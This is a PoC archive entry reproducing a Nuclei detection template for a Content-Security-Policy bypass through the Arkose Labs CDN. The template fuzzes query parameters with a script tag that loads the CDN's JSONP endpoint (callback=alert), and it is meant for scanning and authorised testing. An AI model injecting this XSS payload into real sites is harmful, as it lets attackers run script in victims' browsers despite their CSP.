---
title: 'arkoselabs-cdn-csp-bypass: Content-Security-Policy Bypass - Arkose Labs CDN'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Akrose Labs CDN
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/arkoselabs-cdn-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/3foKIQ35U-QWwSV8FeacfeGrzrKMWLDZ8QiE1QL9g2pcWkxzPw7iF6pFH61p_W238xhFwpCT8y2Jn4WDeGaTlbJkIgrEFnUNgRxF59u7ZqGvgS3UgRkHCA251Vg
references:
- https://nuclei-templates.com/vulnerability/dast/
- https://www.arkoselabs.com/
---

# arkoselabs-cdn-csp-bypass: Content-Security-Policy Bypass - Arkose Labs CDN

> 数据来源：[BiuPoC](https://poc.biu.life/ti/3foKIQ35U-QWwSV8FeacfeGrzrKMWLDZ8QiE1QL9g2pcWkxzPw7iF6pFH61p_W238xhFwpCT8y2Jn4WDeGaTlbJkIgrEFnUNgRxF59u7ZqGvgS3UgRkHCA251Vg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Akrose Labs CDN
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: arkoselabs-cdn-csp-bypass

info:
  name: Content-Security-Policy Bypass - Arkose Labs CDN
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,arkoselabs-cdn,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "arkoselabs.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: arkoselabs_cdn_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://cdn.arkoselabs.com/fc/a/?callback=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "arkoselabs_cdn_csp_xss == true"
# digest: 4a0a00473045022100c813aa01c889699d74f207e4ae5355b40bf2087e5be19dacebf67c48a12b7d6a022062fead245238f8b4cadd48af5f3eafee3e3cd4d2ef860739e2832414cb565ece:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_arkoselabs-cdn-csp-bypass-content-security-policy-bypass-arkose-labs-cdn.yaml`](../../pocs/2025/2025_arkoselabs-cdn-csp-bypass-content-security-policy-bypass-arkose-labs-cdn.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/arkoselabs-cdn-csp-bypass.yaml
- https://nuclei-templates.com/vulnerability/dast/
- https://www.arkoselabs.com/
